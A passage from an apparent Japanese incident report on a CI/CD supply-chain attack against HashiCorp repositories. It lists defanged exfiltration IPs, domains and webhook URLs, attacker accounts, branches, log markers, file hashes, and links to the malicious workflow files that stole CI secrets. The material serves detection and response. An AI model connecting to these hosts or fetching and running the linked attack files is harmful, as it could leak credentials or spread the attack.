GitHub が用意するマシン（GitHub-hosted runner）で使う場合は、ワークフローの最初の手順に 1 行追加するだけです。

```yaml
jobs:
  build:
    runs-on: ubuntu-24.04
    steps:
      - uses: cicd-sensor/cicd-sensor-action@2bc31a18949a77cd5f5bd452f24f00fbb507cdf6 # v0.0.41
      # 以降は今までどおりの手順
```

送信先を並べたルールは、攻撃者が送信先を変えれば効かなくなります。それでも、「テストの最中に外部へ通信した」「1 つのジョブで複数のクラウドの鍵を読んだ」といった振る舞いを検知することや、あとから調べるための記録を残しておくことは、次に同じ手口が使われたときにも役立ちます。

## IoCs

### アカウント・ブランチ・ファイル

| 種別  | 値   |
| --- | --- |
| GitHub アカウント | [`hc-github-team-secure-vault-core`](https://github.com/hc-github-team-secure-vault-core) 、 [`hashibot-web`](https://github.com/hashibot-web) 、 [`hc-github-team-secure-quality`](https://github.com/hc-github-team-secure-quality) |
| コミットの作者 | `github-team-secure-vault-core@ibm.com` （正規のコミットは `@hashicorp.com` ） |
| ブランチ | `probe-6223-*` 、 `probe-6404-*` 、 `probe-6518-*` 、 `probe-6518gh-*` 、 `probe-6582-*` 、 `probe-6726-*` 、 `probe-6858-*` 、 `probe-7128-*` 、 `ci/preview-env-a7f3c1` 、 `ci/envprobe-2f9c1` 、 `ci/awsex-17396` 、参照先 `vault-enterprise@probe-6726-ru-22305` |
| ファイル | `.github/workflows/zz-*.yml` 、 `ci-exfil-17396.yml` 、 `zz_probe_6404_test.go` 、 `zz_probe_6582_test.go` 、 `zzprobe/` （ `TestNoop` ）、 `probe6726.txt` |
| ログの目印 | `PROBE6404:`、 `PROBE6404B:`、 `TOKEN_B64:`、 `B64:`、 `PROBE_TOTAL:`、 `H0:`〜 `H3:` |
| 添付ファイル名 | `probe-out` 、 `t2-out` 、 `t3-out` 、 `t4-out` 、 `t5-out` |

### ネットワーク

| 種別  | 値   | 備考  |
| --- | --- | --- |
| IP  | `32[.]197[.]127[.]15` | 送出先（AWS EC2）。ポート 8443 / 80 / 8080 / 18739（ `HCSEC-2026-64` 記載） |
| IP  | `154[.]192[.]25[.]245` | `HCSEC-2026-64` 記載 |
| IP  | `84[.]75[.]40[.]249` | `HCSEC-2026-64` 記載 |
| IP  | `82[.]47[.]0[.]124` | 攻撃者の試験元（Aikido 社の報告） |
| ドメイン | `app[.]lhr[.]life` （ `196135808be492[.]app[.]lhr[.]life` 、 `7feffc3d6d4b50[.]app[.]lhr[.]life` ） | トンネル経由の送出先（ `app[.]lhr[.]life` は `HCSEC-2026-64` 記載） |
| ドメイン | `euploading[.]com` | `HCSEC-2026-64` 記載（ `mail.tm` 系の使い捨てメール用ドメイン。攻撃者専用インフラではないため、ログ照合時は誤検知に注意） |
| URL | `hxxps://webhook[.]site/88fb5a7f-…` | go-discover / terraform-provider-hcp |
| URL | `hxxps://webhook[.]site/b003ebe2-…` | enos / hashicorp-forge/terraform-provider-enos |
| URL | `hxxps://webhook[.]site/2468c25b-…` | dev-portal（Vercel ビルド） |

### ハッシュ（SHA-256）

| ファイル | SHA-256 |
| --- | --- |
| vault `zz-6223-check.yml` | `8cbab4aaec16dffae8b32928cf04a7f981dd0e01f64ab6e543c694e8eeec7f45` |
| `zz-probe-6404.yml` | `7cc6654495c358972916fe5ee12e5e2cfa39bff18a96d771a8e3a93ae97015ef` |
| `zz-probe-6518.yml` | `adedad1a122258fac89917042983e79e29bfc5bd9e617117958053da509b07bb` |
| `zz-probe-6518gh.yml` | `14b8892a30d33cfc7409f0eb94c47289321c705220132c734140a627bb0bdd9b` |
| enos `zz-call-6726.yml` | `78243e1f829b4b7d67ba5c84e0fb5e6a264e09b56053c2830e142302743e4908` |
| terraform-provider-google `zz-probe-6858.yml` （t3） | `f26923bf0a544271340e08c1645facd69629cb32f4f9d5b5300cc52929b048db` |
| packer `ci-exfil-17396.yml` | `ba5086f8dc817cee2830e73210f001ee216cf5da6cbd3d332937135017e0b49a` |
| dev-portal `next.config.ts` | `49995c5168ca6a4de48a399e5271521b4c53d1c9e900eceb86eacfc7ac4d1a4b` |

## 主な攻撃用ファイルと実行 ID

> ⚠️ 攻撃用ファイルには攻撃者の送信先が書かれています。中身を読むだけにとどめ、送信先への接続や、ファイルのコピー・実行はしないでください。下表の時刻（すべて UTC）と実行 ID のリンク先は、公開されている GitHub Actions API の実行メタデータ（ `api.github.com/.../jobs` ）です（HashiCorp 側の Actions Web ページは現在表示されません）。

| 時刻 (UTC) | ファイル | 実行 ID（Actions API メタデータ） |
| --- | --- | --- |
| 2026-12-05 13:59 UTC | [vault zz-6223-check.yml](https://github.com/hashicorp/vault/blob/418be9a1076c1423f49720460975290807b567ed/.github/workflows/zz-6223-check.yml) | [`47527988287`](https://api.github.com/repos/hashicorp/vault/actions/runs/47527988287/jobs) |
| 2026-12-05 14:16 UTC | [azurerm zz_probe_6404_test.go（ログ出力版）](https://github.com/hashicorp/terraform-provider-azurerm/commit/bcac6a7b2d3d5f00a614497ce0a0a6880441217b) | [`47529544024`](https://api.github.com/repos/hashicorp/terraform-provider-azurerm/actions/runs/47529544024/jobs) |
| 2026-12-05 14:28 UTC | [aws zz-probe-6518gh.yml（CI Vault 狙い）](https://github.com/hashicorp/terraform-provider-aws/blob/66402dc2fb96fa76fd416f6a10b58cccd8db21ce/.github/workflows/zz-probe-6518gh.yml) | [`47530712839`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47530712839/jobs) |
| 2026-12-05 14:51 UTC | [enos zz-probe-6726.yml](https://github.com/hashicorp/enos/blob/03ca0f04ad18c25fefeaf96db878b344e18ad52a/.github/workflows/zz-probe-6726.yml) | [`47532914837`](https://api.github.com/repos/hashicorp/enos/actions/runs/47532914837/jobs) |
| 2026-12-05 15:09 UTC | [enos zz-call-6726.yml（vault-enterprise 呼び出し）](https://github.com/hashicorp/enos/blob/993badbce82c89ed46aa24881fd84e1ba499a396/.github/workflows/zz-call-6726.yml) | [`47534579064`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534579064/jobs) |
| 2026-12-05 15:10 UTC | [enos zz-selfhost-6726.yml](https://github.com/hashicorp/enos/blob/014cbbcffab9805061446c1bced348c55b28b77b/.github/workflows/zz-selfhost-6726.yml) | [`47534667221`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534667221/jobs) |
| 2026-12-05 15:17 UTC | [aws zz-probe-6858.yml（t2）](https://github.com/hashicorp/terraform-provider-aws/commit/0241e07c8007b1daf5e822a64d036a6cc8fa1488) | [`47535349419`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47535349419/jobs) |
| 2026-12-05 15:19 UTC | [google zz-probe-6858.yml（t3： `HC_RELEASES_KEY_PROD` 等）](https://github.com/hashicorp/terraform-provider-google/blob/7e3f34ce61931e161227c410b7429f308d14e699/.github/workflows/zz-probe-6858.yml) | [`47535520042`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535520042/jobs) |
| 2026-12-05 15:20 UTC | [google zz-probe-6858.yml（t4： `TF_PROVIDER_RELEASE_TERRAFORM_REGISTRY_SYNC_TOKEN` 等）](https://github.com/hashicorp/terraform-provider-google/blob/8369f770bea6e950e43a4bc52c0a092da5ff3908/.github/workflows/zz-probe-6858.yml) | [`47535606077`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535606077/jobs) |
| 2026-12-05 16:49 UTC | [aws zz-probe-7128.yml](https://github.com/hashicorp/terraform-provider-aws/commit/d9b71d8c37be78875b76da0a3a8834e7ff5aec50) | [`47544253862`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47544253862/jobs) |
| 2026-12-05 18:48 UTC | [dev-portal add-preview-url-to-cloud-idp.ts](https://github.com/hashicorp/dev-portal/commit/adc59fe218b81e710f4034d30726398390b067da) | [`47555843043`](https://api.github.com/repos/hashicorp/dev-portal/actions/runs/47555843043/jobs) |
| 2026-12-05 19:54 UTC | [packer ci-exfil-17396.yml](https://github.com/hashicorp/packer/commit/073a58889fe86294a2a806181cf77c281d4d2056) | [`47562264832`](https://api.github.com/repos/hashicorp/packer/actions/runs/47562264832/jobs) |
